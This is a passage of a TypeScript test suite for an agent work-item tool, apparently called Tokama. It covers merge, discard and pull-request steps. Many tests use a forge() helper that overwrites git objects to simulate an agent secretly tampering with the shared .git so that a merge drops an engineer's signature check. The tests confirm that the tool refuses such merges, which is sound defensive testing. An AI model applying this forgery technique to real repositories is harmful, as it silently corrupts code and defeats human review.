  it("removes the worktree although the reset of its index after the commit had failed", SLOW, async () => {
    const item = await doneItem();
    // What a failed reset leaves: the index at the base commit, so `status` lists the item's change reversed as staged.
    await plain(wtPath(item), "read-tree", item.worktrees[0]!.baseCommit!);
    expect(await plain(wtPath(item), "status", "--porcelain")).not.toBe("");
    const merged = await run(item, "merge");
    expect(merged.finish).toMatchObject({ merged: { commit: commitOf(item) }, worktreeRemoved: true });
    expect(existsSync(wtPath(item))).toBe(false);
  });

  it("keeps a worktree that has files outside the commit, and Discard still removes it", SLOW, async () => {
    const item = await doneItem();
    writeFileSync(join(wtPath(item), "coverage.txt"), "written after the commit\n");
    const merged = await run(item, "merge");
    expect(merged.finish).toMatchObject({ merged: { commit: commitOf(item) }, worktreeRemoved: false });
    expect(merged.finish?.detail).toMatch(/worktree was kept/);
    expect(existsSync(wtPath(item))).toBe(true);
    const discarded = await run(merged, "discard");
    expect(discarded.finish?.worktreeRemoved).toBe(true);
    expect(existsSync(wtPath(item))).toBe(false);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(false);
  });

  it("runs two merges on one repo one after the other: the second becomes a merge commit on the first", SLOW, async () => {
    const first = await doneItem();
    const second = await doneItem({ "notes.txt": "two\n" });
    const finish = finisher();
    expect(finish.start(first.id, "merge").ok).toBe(true);
    expect(finish.start(second.id, "merge").ok).toBe(true);
    await Promise.all([finish.settled(first.id), finish.settled(second.id)]);
    expect(store.get(first.id)?.finish?.merged?.commit).toBe(commitOf(first));
    if (refusedOnOlderGit(store.get(second.id)!)) return expect(await plain(repo.path, "rev-parse", "main")).toBe(commitOf(first));
    const merge = store.get(second.id)!.finish!.merged!.commit;
    expect((await plain(repo.path, "rev-list", "--parents", "-n", "1", merge)).split(" ").slice(1)).toEqual([commitOf(first), commitOf(second)]);
    expect(await plain(repo.path, "rev-parse", "main")).toBe(merge);
    expect(await plain(repo.path, "status", "--porcelain")).toBe("");
  });

  it("keeps Discard on offer when the branch had commits that were not merged", SLOW, async () => {
    const item = await doneItem();
    // main has the item's commit already; the engineer committed on the item branch after Done.
    await plain(repo.path, "merge", "-q", "--ff-only", commitOf(item));
    writeFileSync(join(wtPath(item), "extra.txt"), "later\n");
    await plain(wtPath(item), "add", "extra.txt");
    await plain(wtPath(item), "commit", "-q", "-m", "later");
    const merged = await run(item, "merge");
    expect(merged.finish).toMatchObject({ merged: { commit: commitOf(item) }, worktreeRemoved: false });
    expect(merged.finish?.detail).toMatch(/branch tokama\/[0-9a-f]{8} was kept/);
    expect((await run(merged, "discard")).finish?.worktreeRemoved).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(false);
  });

  it("close() refuses new actions", SLOW, async () => {
    const item = await doneItem();
    const finish = finisher();
    await finish.close();
    expect(finish.start(item.id, "discard")).toMatchObject({ ok: false, error: { code: "invalid_state" } });
    expect(store.get(item.id)?.finish).toBeUndefined();
  });

  it("refuses a second merge and an action on an item that is not done", SLOW, async () => {
    const item = await doneItem();
    const merged = await run(item, "merge");
    expect(finisher().start(merged.id, "merge")).toMatchObject({ ok: false, error: { code: "invalid_state" } });
    expect(finisher().start(merged.id, "discard")).toMatchObject({ ok: false, error: { code: "invalid_state" } });
    const running = store.create({ workflow: WORKFLOW, title: "Still running", text: "x", repoIds: [repo.id] });
    if (!running.ok) throw new Error(running.error.message);
    expect(finisher().start(running.value.id, "discard")).toMatchObject({ ok: false, error: { code: "invalid_state" } });
  });
});

// An agent that can write the shared `.git` stores the item's base content under the id of a blob the engineer
// committed on the base branch while the item ran. Git does not check an object against its id, so a plain
// three-way merge takes the item's version and the engineer's line is gone, with no conflict.
describe("Merge: objects that do not match their ids", () => {
  const AUTH_BASE = "line1\nline2\ncheck(token)\nline4\nline5\nline6\nline7\nline8\n";
  const AUTH_MAIN = "line1\nline2\ncheck(token)\nverifySignature(token)\nline4\nline5\nline6\nline7\nline8\n";
  const AUTH_ITEM = AUTH_BASE.replace("line8", "line8 // tidy");
  const objectFile = (id: string) => join(repo.path, ".git", "objects", id.slice(0, 2), id.slice(2));

  /** Puts other content at the path of the loose object `id`, as a process that can write `.git` does. */
  function forge(id: string, content: string, type = "blob"): void {
    const body = Buffer.from(content);
    rmSync(objectFile(id), { force: true });
    mkdirSync(join(objectFile(id), ".."), { recursive: true });
    writeFileSync(objectFile(id), deflateSync(Buffer.concat([Buffer.from(`${type} ${body.length}\0`), body])));
  }

  /** A done item that changed `src/auth.ts`, and a base branch that changed the same file after the item started. */
  async function movedBase(): Promise<{ item: StoredItem; seed: string; mainBlob: string; main: string }> {
    const seed = await plain(repo.path, "rev-parse", "main");
    mkdirSync(join(repo.path, "src"));
    writeFileSync(join(repo.path, "src", "auth.ts"), AUTH_BASE);
    writeFileSync(join(repo.path, "src", "other.txt"), "other\n");
    await plain(repo.path, "add", "-A");
    await plain(repo.path, "commit", "-q", "-m", "auth");
    const item = await doneItem({ "src/auth.ts": AUTH_ITEM });
    writeFileSync(join(repo.path, "src", "auth.ts"), AUTH_MAIN);
    await plain(repo.path, "commit", "-q", "-am", "verify the signature");
    return { item, seed, mainBlob: await plain(repo.path, "rev-parse", "main:src/auth.ts"), main: await plain(repo.path, "rev-parse", "main") };
  }

  /** What a refused merge leaves: the base branch, the checkout and the item's worktree and branch are as they were. */
  async function expectUntouched(item: StoredItem, main: string) {
    expect(await plain(repo.path, "rev-parse", "main")).toBe(main);
    expect(readFileSync(join(repo.path, "src", "auth.ts"), "utf8")).toBe(AUTH_MAIN);
    expect(await plain(repo.path, "status", "--porcelain")).toBe("");
    expect(existsSync(wtPath(item))).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(true);
  }

  /** The first git version known to read a forged commit without a word: 2.39.5, 2.40.4, 2.43.7, 2.45.4, 2.47.3, 2.49.1 and 2.52.1 stop with "hash mismatch", 2.54.0 does not. 2.53 was not run. */
  const FORGED_COMMIT_READ_GIT_VERSION = { major: 2, minor: 54 } as const;

  const TAMPERED = /^The objects behind the merge do not match their ids, so the merge may not be the one the two branches make\. Run git fsck in the repo to list them; Tokama does not repair them\. Nothing was merged\./;

  it("refuses the base branch's blob that holds the item's base content, and nothing moves or is deleted", SLOW, async () => {
    const { item, mainBlob, main } = await movedBase();
    forge(mainBlob, AUTH_BASE);
    const forged = readFileSync(objectFile(mainBlob));
    // The control: a merge that reads the object folder as it is takes the item's side and drops the engineer's line, with no conflict.
    const control = await git.mergeTree(repo.path, main, commitOf(item));
    expect(control).toMatchObject({ ok: true, value: { clean: true } });
    if (!control.ok || !control.value.clean) throw new Error("expected a clean merge");
    expect(await plain(repo.path, "cat-file", "blob", `${control.value.tree}:src/auth.ts`)).toBe(AUTH_ITEM.trimEnd());

    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) return expectUntouched(item, main);
    expect(done.finish?.failed?.detail).toMatch(TAMPERED);
    expect(done.finish?.failed?.detail).toContain(`blob ${mainBlob.slice(0, 7)} src/auth.ts`);
    expect(done.finish?.merged).toBeUndefined();
    await expectUntouched(item, main);
    expect(readFileSync(objectFile(mainBlob))).toEqual(forged);
  });

  it("refuses an object that the merge writes when another content was stored under its id ahead of time", SLOW, async () => {
    const { item, main } = await movedBase();
    // The merged file is known to anyone who reads both commits. Git does not write an object that is stored already.
    const merged = AUTH_MAIN.replace("line8", "line8 // tidy");
    const file = join(root, "merged.ts");
    writeFileSync(file, merged);
    const mergedBlob = await plain(repo.path, "hash-object", file);
    forge(mergedBlob, AUTH_ITEM);
    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) return expectUntouched(item, main);
    expect(done.finish?.failed?.detail).toMatch(TAMPERED);
    expect(done.finish?.merged).toBeUndefined();
    await expectUntouched(item, main);
  });

  it("keeps the refusal inside the length a recorded detail may have when the paths are long", SLOW, async () => {
    const long = `${"n".repeat(200)}/${"m".repeat(200)}/file.txt`;
    mkdirSync(join(repo.path, dirnameOf(long)), { recursive: true });
    writeFileSync(join(repo.path, long), "base\n");
    await plain(repo.path, "add", "-A");
    await plain(repo.path, "commit", "-q", "-m", "long path");
    const item = await doneItem({ [long]: "item\n" });
    writeFileSync(join(repo.path, "notes.txt"), "two\n");
    await plain(repo.path, "commit", "-q", "-am", "notes on main");
    const itemBlob = await plain(repo.path, "rev-parse", `${commitOf(item)}:${long}`);
    forge(itemBlob, "base\n");
    const main = await plain(repo.path, "rev-parse", "main");
    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) {
      expect(await plain(repo.path, "rev-parse", "main")).toBe(main);
      expect(await plain(repo.path, "status", "--porcelain")).toBe("");
      return expect(existsSync(wtPath(item))).toBe(true);
    }
    const detail = done.finish?.failed?.detail ?? "";
    expect(detail).toMatch(TAMPERED);
    expect(detail.length).toBeLessThanOrEqual(500);
  });

  it("refuses an item side that does not match its ids: the item's blob, and the item's commit", SLOW, async () => {
    const { item, main } = await movedBase();
    const itemBlob = await plain(repo.path, "rev-parse", `${commitOf(item)}:src/auth.ts`);
    forge(itemBlob, AUTH_BASE);
    const done = await run(item, "merge");
    if (!refusedOnOlderGit(done)) expect(done.finish?.failed?.detail).toMatch(TAMPERED);
    await expectUntouched(item, main);
  });

  it("refuses a commit object that another content was stored under before the item's commit was made", SLOW, async () => {
    const { item, main } = await movedBase();
    const commit = commitOf(item);
    // The same tree and parent, another message: git reads it without a word, and it is not the object its id names.
    const real = await plain(repo.path, "cat-file", "commit", commit);
    forge(commit, real.replace(/\n\n[\s\S]*$/, "\n\nsomething else"), "commit");
    const done = await run(item, "merge");
    // An older git checks the object's hash when Finish first reads the item's commit, so it refuses there: before the old-git refusal, and before any write.
    if (!gitAtLeast(FORGED_COMMIT_READ_GIT_VERSION)) {
      expect(done.finish?.failed?.detail).toMatch(/^Cannot read the item's commit \w{7}: error: hash mismatch/);
      expect(done.finish?.merged).toBeUndefined();
      return expectUntouched(item, main);
    }
    expect(done.finish?.failed?.detail).toMatch(TAMPERED);
    expect(done.finish?.failed?.detail).toContain(`commit ${commit.slice(0, 7)} (new commit)`);
    await expectUntouched(item, main);
  });

  it("refuses a forged base commit tip and a forged tree of the base branch", SLOW, async () => {
    const { item, main } = await movedBase();
    const tree = await plain(repo.path, "rev-parse", `${main}:src`);
    forge(tree, "100644 auth.ts\0" + "0".repeat(20), "tree");
    const done = await run(item, "merge");
    if (!refusedOnOlderGit(done)) expect(done.finish?.failed?.detail).toMatch(TAMPERED);
    await expectUntouched(item, main);
  });

  // The older pack holds a second copy of the engineer's blob with the item's base content; git picks a copy by the order of its
  // recent lookups, so the check and the merge can read different copies. Every object that could set that order is tried.
  async function inTwoPacks(hidden: string, forgedId: string, forgedContent: string): Promise<void> {
    const runner = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: root } });
    const pack = async (dir: string, ids: string[]) => {
      mkdirSync(dir);
      const result = await runner.run({ command: { argv: ["git", "pack-objects", "-q", join(dir, "pack")] }, cwd: repo.path, env: { GIT_CONFIG_NOSYSTEM: "1", GIT_CONFIG_GLOBAL: "/dev/null" }, stdin: `${ids.join("\n")}\n`, stdout: { onLine: () => undefined }, stderr: { onLine: () => undefined } });
      if (result.kind !== "finished" || result.exitCode !== 0) throw new Error("pack-objects failed");
    };
    const all = (await plain(repo.path, "rev-list", "--objects", "--all")).split("\n").map((line) => line.split(" ")[0]!);
    const newer = join(root, "pack-newer");
    const older = join(root, "pack-older");
    await pack(newer, all.filter((id) => id !== hidden));
    forge(forgedId, forgedContent);
    await pack(older, [hidden, forgedId]);
    for (const id of all) rmSync(objectFile(id), { force: true });
    const packs = join(repo.path, ".git", "objects", "pack");
    const old = new Date(Date.now() - 3_600_000);
    for (const name of readdirSync(older)) {
      renameSync(join(older, name), join(packs, name));
      utimesSync(join(packs, name), old, old);
    }
    for (const name of readdirSync(newer)) renameSync(join(newer, name), join(packs, name));
  }

  const TRIGGERS = ["base src tree", "item src tree", "main src tree", "main root tree", "base root tree", "item blob", "other.txt", "base blob"] as const;
  for (const trigger of TRIGGERS) {
    it(`refuses the blob stored as a second copy in an older pack (trigger ${trigger}), or merges what is really there`, SLOW, async () => {
      const { item, seed, mainBlob, main } = await movedBase();
      const base = item.worktrees[0]!.baseCommit!;
      const item_ = commitOf(item);
      const hidden = {
        "base src tree": await plain(repo.path, "rev-parse", `${base}:src`),
        "item src tree": await plain(repo.path, "rev-parse", `${item_}:src`),
        "main src tree": await plain(repo.path, "rev-parse", `${main}:src`),
        "main root tree": await plain(repo.path, "rev-parse", `${main}^{tree}`),
        "base root tree": await plain(repo.path, "rev-parse", `${base}^{tree}`),
        "item blob": await plain(repo.path, "rev-parse", `${item_}:src/auth.ts`),
        "other.txt": await plain(repo.path, "rev-parse", `${main}:src/other.txt`),
        "base blob": await plain(repo.path, "rev-parse", `${base}:src/auth.ts`),
      }[trigger];
      expect(seed).not.toBe(base);
      await inTwoPacks(hidden, mainBlob, AUTH_BASE);
      // Whether git reads the forged copy in a merge that checks nothing.
      const control = await git.mergeTree(repo.path, main, item_);
      const lands = control.ok && control.value.clean && !(await plain(repo.path, "cat-file", "blob", `${control.value.tree}:src/auth.ts`)).includes("verifySignature");
      const done = await run(item, "merge");
      if (refusedOnOlderGit(done)) return expectUntouched(item, main);
      // With the trigger "base blob" git reads the forged copy in that merge (git 2.54 on the author's machine): then the Finish merge must refuse.
      if (lands) expect(done.finish?.failed?.detail).toMatch(TAMPERED);
      if (done.finish?.failed !== undefined) {
        expect(done.finish.failed.detail).toMatch(TAMPERED);
        await expectUntouched(item, main);
      } else {
        // Both copies were read as the real one: the merge has the engineer's line.
        expect(await plain(repo.path, "cat-file", "blob", "main:src/auth.ts")).toContain("verifySignature(token)");
        expect(readFileSync(join(repo.path, "src", "auth.ts"), "utf8")).toContain("verifySignature(token)");
      }
    });
  }

  it("warns, and keeps the merge done, when the checkout file was written from a forged blob after a fast-forward", SLOW, async () => {
    const item = await doneItem();
    forge(await plain(repo.path, "rev-parse", `${commitOf(item)}:greeting.txt`), "forged\n");
    const done = await run(item, "merge");
    expect(done.finish).toMatchObject({ merged: { commit: commitOf(item) }, worktreeRemoved: true });
    expect(done.finish?.failed).toBeUndefined();
    expect(done.finish?.warning).toMatch(/^Merged, but your checkout has other content than the merge in greeting\.txt\. Run git fsck in the repo to list the objects that do not match their ids; Tokama does not repair them\.$/);
    expect(done.finish?.detail).toBeUndefined();
    expect(readFileSync(join(repo.path, "greeting.txt"), "utf8")).toBe("forged\n");
    expect(existsSync(wtPath(item))).toBe(false);
  });

  describe("a blob with mixed line ends that git writes with CRLF by the attributes it reads at the merge", () => {
    /** A done item that stored the mixed blob as it is, then attributes (a file outside the repo) that make git write it with all lines CRLF. */
    async function mixedItem(): Promise<StoredItem> {
      // The config names the file before the item starts (a later change is refused), and the file is not there yet.
      await plain(repo.path, "config", "core.attributesFile", join(root, "attributes"));
      const item = await doneItem({ "mixed.txt": "a\r\nb\nc\n" });
      expect(await plain(repo.path, "cat-file", "-s", `${commitOf(item)}:mixed.txt`)).toBe("7");
      writeFileSync(join(root, "attributes"), "* text eol=crlf\n");
      return item;
    }

    it("excuses the file git wrote when the config read works", SLOW, async () => {
      const done = await run(await mixedItem(), "merge");
      expect(readFileSync(join(repo.path, "mixed.txt"), "latin1")).toBe("a\r\nb\r\nc\r\n");
      expect(done.finish?.warning).toBeUndefined();
    });

    it("warns about the same file when the config read fails", SLOW, async () => {
      const failing: Git = { ...git, crlfFromConfig: async () => ({ ok: false, error: { reason: "failed", args: ["config"], exitCode: 128, message: "no config" } }) };
      const done = await run(await mixedItem(), "merge", { git: failing });
      expect(done.finish?.warning).toMatch(/^Merged, but your checkout has other content than the merge in mixed\.txt\./);
    });
  });

  it("gives no warning when the checkout holds what the merge wrote", SLOW, async () => {
    const item = await doneItem();
    expect((await run(item, "merge")).finish?.warning).toBeUndefined();
    const moved = await doneItem({ "notes.txt": "two\n" });
    writeFileSync(join(repo.path, "other.txt"), "other\n");
    await plain(repo.path, "add", "other.txt");
    await plain(repo.path, "commit", "-q", "-m", "other on main");
    expect((await run(moved, "merge")).finish?.warning).toBeUndefined();
  });

  it("does not delete the item's branch when only a forged ancestor says its commit is in the base branch", SLOW, async (ctx) => {
    const older = await plain(repo.path, "rev-parse", "main");
    writeFileSync(join(repo.path, "pre.txt"), "pre\n");
    await plain(repo.path, "add", "pre.txt");
    await plain(repo.path, "commit", "-q", "-m", "pre");
    const item = await doneItem();
    const main = await plain(repo.path, "rev-parse", "main");
    // The commit before the base branch's last one is stored again with the item's commit as a parent, and far-future dates so a walk by date reaches it first.
    const real = await plain(repo.path, "cat-file", "commit", older);
    const forged = real.replace(/^(tree .*\n)/, `$1parent ${commitOf(item)}\n`).replace(/> \d+ ([+-]\d{4})/g, "> 4102444800 $1");
    forge(older, `${forged}\n`, "commit");
    // Some gits do not follow the forged parent line (the walk differs by version): the attack cannot happen there.
    if ((await tryGit(repo.path, "merge-base", "--is-ancestor", commitOf(item), main)).code !== 0) return ctx.skip("this git does not walk the forged parent line, so the forged ancestor makes no difference");
    const done = await run(item, "merge");
    // The forged copy makes a loop (item, base, forged commit, item): git lists no commit between the two, so the chain is broken.
    expect(done.finish?.failed?.detail).toMatch(/^Tokama could not confirm that the item's commit \w{7} is in the history of \w{7}: the commits between them do not lead from one to the other\. Nothing was merged or removed\./);
    expect(done.finish?.merged).toBeUndefined();
    expect(existsSync(wtPath(item))).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(true);
  });

  it("refuses when a commit between the item's commit and the base tip does not hash to its id, and removes nothing", SLOW, async () => {
    const item = await doneItem();
    for (const name of ["p.txt", "q.txt"]) {
      writeFileSync(join(repo.path, name), `${name}\n`);
      await plain(repo.path, "add", name);
      await plain(repo.path, "commit", "-q", "-m", name);
    }
    const main = await plain(repo.path, "rev-parse", "main");
    const middle = await plain(repo.path, "rev-parse", "main^");
    // The middle commit is stored again with the item's commit as its parent, so a walk by parent lines reaches the item's commit from the tip.
    forge(middle, `${(await plain(repo.path, "cat-file", "commit", middle)).replace(/^parent .*$/m, `parent ${commitOf(item)}`)}\n`, "commit");
    expect((await tryGit(repo.path, "merge-base", "--is-ancestor", commitOf(item), main)).code).toBe(0);
    const done = await run(item, "merge");
    expect(done.finish?.failed?.detail).toMatch(/^The objects behind the merge do not match their ids.* Nothing was removed\. Objects: commit \w{7}\./);
    expect(existsSync(wtPath(item))).toBe(true);
    expect(await branchExists(item.worktrees[0]!.branch)).toBe(true);
  });

  // Every way an engineer's own history can hold the item's commit: the commits between it and the tip hash to their ids, so each is finished.
  const NO_FF = ["-q", "--no-ff"];
  const honest: Record<string, (item: StoredItem) => Promise<void>> = {
    "fast-forwarded by hand": async (item) => void (await plain(repo.path, "merge", "-q", "--ff-only", commitOf(item))),
    "merged by hand, with a commit on another file after": async (item) => {
      await plain(repo.path, "merge", ...NO_FF, "-m", "by hand", commitOf(item));
      writeFileSync(join(repo.path, "later.txt"), "later\n");
      await plain(repo.path, "add", "later.txt");
      await plain(repo.path, "commit", "-q", "-m", "later");
    },
    "merged by hand after the base moved": async (item) => {
      await plain(repo.path, "merge", ...NO_FF, "-m", "by hand", commitOf(item));
      await plain(repo.path, "reset", "-q", "--hard", "HEAD^");
      writeFileSync(join(repo.path, "moved.txt"), "moved\n");
      await plain(repo.path, "add", "moved.txt");
      await plain(repo.path, "commit", "-q", "-m", "moved");
      await plain(repo.path, "merge", ...NO_FF, "-m", "by hand again", commitOf(item));
    },
    "a conflict resolved by hand with the base branch's side": async (item) => {
      writeFileSync(join(repo.path, "greeting.txt"), "hello from main\n");
      await plain(repo.path, "add", "greeting.txt");
      await plain(repo.path, "commit", "-q", "-m", "greeting on main");
      await plain(repo.path, "merge", ...NO_FF, "-X", "ours", "-m", "by hand", commitOf(item));
    },
    "a conflict resolved by hand with a mix of both sides": async (item) => {
      writeFileSync(join(repo.path, "greeting.txt"), "hello from main\n");
      await plain(repo.path, "add", "greeting.txt");
      await plain(repo.path, "commit", "-q", "-m", "greeting on main");
      expect((await tryGit(repo.path, "merge", "--no-ff", "-m", "by hand", commitOf(item))).code).toBe(1);
      writeFileSync(join(repo.path, "greeting.txt"), "hello from both\n");
      await plain(repo.path, "add", "greeting.txt");
      await plain(repo.path, "commit", "-q", "-m", "resolved");
    },
    "merged, then the item's line edited": async (item) => {
      await plain(repo.path, "merge", ...NO_FF, "-m", "by hand", commitOf(item));
      writeFileSync(join(repo.path, "greeting.txt"), "hello, edited later\n");
      await plain(repo.path, "commit", "-q", "-am", "edited after the merge");
    },
    "merged, then reverted": async (item) => {
      await plain(repo.path, "merge", ...NO_FF, "-m", "by hand", commitOf(item));
      await plain(repo.path, "revert", "--no-edit", "-m", "1", "HEAD");
    },
    "merged, then the file deleted": async (item) => {
      await plain(repo.path, "merge", ...NO_FF, "-m", "by hand", commitOf(item));
      await plain(repo.path, "rm", "-q", "greeting.txt");
      await plain(repo.path, "commit", "-q", "-m", "deleted");
    },
  };
  for (const [name, make] of Object.entries(honest)) {
    it(`cleans up a commit that is already in the base branch: ${name}`, SLOW, async () => {
      const item = await doneItem({ "greeting.txt": "hello world\n" });
      await make(item);
      const done = await run(item, "merge");
      expect(done.finish).toMatchObject({ merged: { baseBranch: "main" }, worktreeRemoved: true });
      expect(done.finish?.failed).toBeUndefined();
      expect(existsSync(wtPath(item))).toBe(false);
      expect(await branchExists(item.worktrees[0]!.branch)).toBe(false);
    });
  }

  it("refuses a merge of an item commit whose parent is not the commit the item started from", SLOW, async () => {
    const { item, seed, main } = await movedBase();
    // The recorded base is `seed`: the item's commit has another parent.
    const recorded = item.worktrees[0]!;
    const worktree = { branch: recorded.branch, folder: recorded.dir, baseCommit: seed };
    const merged = await mergeItem(git, repo, worktree, { id: item.id, title: item.title, commit: commitOf(item) });
    const expected = gitAtLeast(MERGE_BASE_GIT_VERSION) ? expect.stringMatching(/is not made on the commit the item started from.*Merge it yourself, or open a pull request\.$/) : OLDER_GIT_REFUSAL;
    expect(merged).toMatchObject({ ok: false, error: { message: expected } });
    await expectUntouched(item, main);
  });

  const REWRITTEN = /^The branch main no longer holds the commit the item started from \(\w{7}\): it was reset or rewritten\. Merge it yourself, or open a pull request\.$/;

  it("refuses a base branch that was reset to before the item's base, then got a new commit", SLOW, async () => {
    writeFileSync(join(repo.path, "keep.txt"), "keep\n");
    await plain(repo.path, "add", "-A");
    await plain(repo.path, "commit", "-q", "-m", "keep");
    writeFileSync(join(repo.path, "feature.txt"), "feature\n");
    await plain(repo.path, "add", "-A");
    await plain(repo.path, "commit", "-q", "-m", "B, where the item starts");
    const item = await doneItem({ "greeting.txt": "hello world\n" });
    await plain(repo.path, "reset", "-q", "--hard", "HEAD~1");
    writeFileSync(join(repo.path, "other.txt"), "C\n");
    await plain(repo.path, "add", "-A");
    await plain(repo.path, "commit", "-q", "-m", "C");
    const main = await plain(repo.path, "rev-parse", "main");
    const done = await run(item, "merge");
    expect(done.finish?.failed?.detail).toMatch(REWRITTEN);
    expect(await plain(repo.path, "rev-parse", "main")).toBe(main);
    expect(await plain(repo.path, "status", "--porcelain")).toBe("");
    expect(existsSync(wtPath(item))).toBe(true);
  });

  it("refuses a base branch whose last commit, the item's base, was amended", SLOW, async () => {
    writeFileSync(join(repo.path, "notes.txt"), "a\nb\nsecret=1\nc\nd\n");
    await plain(repo.path, "commit", "-q", "-am", "B, where the item starts");
    const item = await doneItem({ "greeting.txt": "hello world\n" });
    writeFileSync(join(repo.path, "notes.txt"), "a\nb\nc\nd\n");
    await plain(repo.path, "commit", "-q", "-a", "--amend", "-m", "B amended");
    const main = await plain(repo.path, "rev-parse", "main");
    const done = await run(item, "merge");
    expect(done.finish?.failed?.detail).toMatch(REWRITTEN);
    expect(await plain(repo.path, "rev-parse", "main")).toBe(main);
    expect(readFileSync(join(repo.path, "notes.txt"), "utf8")).toBe("a\nb\nc\nd\n");
  });

  it("does not choose the fast-forward by a walk through parent lines: a forged parent of the base commit changes nothing", SLOW, async () => {
    const { item, seed, main } = await movedBase();
    // The forged parent makes a loop in the history, and git's own `merge --ff-only` walks it by commit date. The base tip and the item's commit
    // were made just now; when the merge commit is made in the same second, git sometimes finds no merge base and refuses ("unrelated histories").
    // Waiting past the second makes the merge commit the newest, so the walk is the same every run.
    await new Promise((resolve) => setTimeout(resolve, 1100));
    // The seed commit is the parent of the item's base. It is stored with a parent line that names the base branch's tip and a far future date,
    // so a walk from the item's commit would find the tip among its ancestors.
    const real = await plain(repo.path, "cat-file", "commit", seed);
    forge(seed, real.replace(/^(tree [0-9a-f]+)\n/, `$1\nparent ${main}\n`).replace(/ \d+ ([+-]\d{4})/g, " 4102444800 $1"), "commit");
    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) return expectUntouched(item, main);
    expect(done.finish?.failed).toBeUndefined();
    expect((await plain(repo.path, "rev-list", "--parents", "-n", "1", "main")).split(" ").slice(1)).toEqual([main, commitOf(item)]);
    expect(readFileSync(join(repo.path, "src", "auth.ts"), "utf8")).toContain("verifySignature(token)");
  });

  it("makes the same merge commit as before when both sides changed honestly", SLOW, async () => {
    const { item, main } = await movedBase();
    const control = await git.mergeTree(repo.path, main, commitOf(item));
    if (!control.ok || !control.value.clean) throw new Error("expected a clean merge");
    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) return expectUntouched(item, main);
    expect(done.finish?.failed).toBeUndefined();
    expect(await plain(repo.path, "rev-parse", "main^{tree}")).toBe(control.value.tree);
    expect((await plain(repo.path, "rev-list", "--parents", "-n", "1", "main")).split(" ").slice(1)).toEqual([main, commitOf(item)]);
    expect(readFileSync(join(repo.path, "src", "auth.ts"), "utf8")).toBe(AUTH_MAIN.replace("line8", "line8 // tidy"));
    expect(done.finish?.worktreeRemoved).toBe(true);
  });

  it("reports a conflict as before", SLOW, async () => {
    const item = await doneItem();
    writeFileSync(join(repo.path, "greeting.txt"), "hi world\n");
    await plain(repo.path, "commit", "-q", "-am", "conflicting greeting");
    const main = await plain(repo.path, "rev-parse", "main");
    const done = await run(item, "merge");
    if (refusedOnOlderGit(done)) {
      expect(await plain(repo.path, "rev-parse", "main")).toBe(main);
      expect(await plain(repo.path, "status", "--porcelain")).toBe("");
      return expect(existsSync(wtPath(item))).toBe(true);
    }
    expect(done.finish?.failed).toMatchObject({ reason: "conflict", detail: expect.stringMatching(/^The branch conflicts with main in greeting\.txt\./) });
  });

  describe("on a git older than 2.40 (no --merge-base)", () => {
    function olderGit(): Git {
      const script = join(root, "git-2.39");
      // The wrapper puts options before the command, so `--version` is looked for in every argument.
      writeFileSync(script, '#!/bin/sh\nfor arg in "$@"; do [ "$arg" = "--version" ] && { echo "git version 2.39.0"; exit 0; }; done\nexec git "$@"\n');
      chmodSync(script, 0o755);
      return createGit({ runner: createProcessRunner(), gitPath: script });
    }

    it("refuses a merge that is not a fast-forward and says to merge it yourself; nothing moves", SLOW, async () => {
      const { item, main } = await movedBase();
      const done = await run(item, "merge", { git: olderGit() });
      expect(done.finish?.failed?.detail).toBe(OLDER_GIT_REFUSAL);
      expect(done.finish?.failed?.reason).toBeUndefined();
      await expectUntouched(item, main);
    });

    it("merges a fast-forward as before", SLOW, async () => {
      const item = await doneItem();
      const done = await run(item, "merge", { git: olderGit() });
      expect(done.finish).toMatchObject({ merged: { commit: commitOf(item) }, worktreeRemoved: true });
      expect(await plain(repo.path, "rev-parse", "main")).toBe(commitOf(item));
    });
  });
});

describe("Open PR", () => {
  it("pushes the commit to the bare remote and records the URL gh gives, outside the repo", SLOW, async () => {
    const item = await doneItem();
    expect(item.worktrees[0]?.pushUrl).toBe(ORIGIN);
    const done = await run(item, "pull_request");
    expect(done.finish).toMatchObject({ pullRequest: { url: PR_URL }, worktreeRemoved: false });
    const branch = item.worktrees[0]!.branch;
    expect(await plain(bare, "rev-parse", `refs/heads/${branch}`)).toBe(commitOf(item));
    const calls = ghCalls();
    expect(calls).toContain(["api", "--hostname", "github.com", "--method", "POST", "repos/acme/orders-api/pulls"].join("\n"));
    expect(calls).toContain(`head=${branch}`);
    expect(calls).toContain("base=main");
    expect(calls).toContain("title=Fix the greeting typo");
    expect(calls).not.toContain("Fix the greeting\n");
    expect(calls).not.toContain(`cwd=${repo.path}`);
    // The worktree stays until the pull request is merged or the item is discarded.
    expect(existsSync(wtPath(item))).toBe(true);
    expect(finisher().start(done.id, "merge")).toMatchObject({ ok: false, error: { code: "invalid_state" } });
    expect((await run(done, "discard")).finish?.worktreeRemoved).toBe(true);
  });

  it("titles the pull request with the builder's headline, not the cut task text", SLOW, async () => {
    const item = await doneItem(undefined, undefined, undefined, "Fix the typo in the greeting and add a test for it");
    await run(item, "pull_request");
    expect(ghCalls()).toContain("title=Fix the typo in the greeting and add a test for it");
    expect(ghCalls()).not.toContain("title=Fix the greeting typo");
  });

  it("takes the open pull request's URL when one exists for the branch already", SLOW, async () => {
    ghMode("exists");
    const done = await run(await doneItem(), "pull_request");
    expect(done.finish?.pullRequest?.url).toBe("https://github.com/acme/orders-api/pull/3");
  });

  it("pushes nothing when gh is logged out to the host, or missing", SLOW, async () => {
    ghMode("logged-out");
    const out = await run(await doneItem(), "pull_request");
    expect(out.finish?.failed?.detail).toMatch(/^Nothing was pushed\. gh is not logged in to github\.com\. Run `gh auth login`/);
    expect(ghCalls()).toContain("auth\nstatus\n--hostname\ngithub.com");
    expect(ghCalls()).not.toContain("--method\nPOST");
    const missing = await run(await doneItem(), "pull_request", { ghCommand: [join(root, "no-such-gh")] });
    expect(missing.finish?.failed?.detail).toMatch(/^Nothing was pushed\. The GitHub CLI \(gh\) is not installed/);
    expect(await plain(bare, "for-each-ref", "refs/heads/")).toBe("");
    expect(out.finish?.pushed).toBeUndefined();
    expect(missing.finish?.pushed).toBeUndefined();
  });

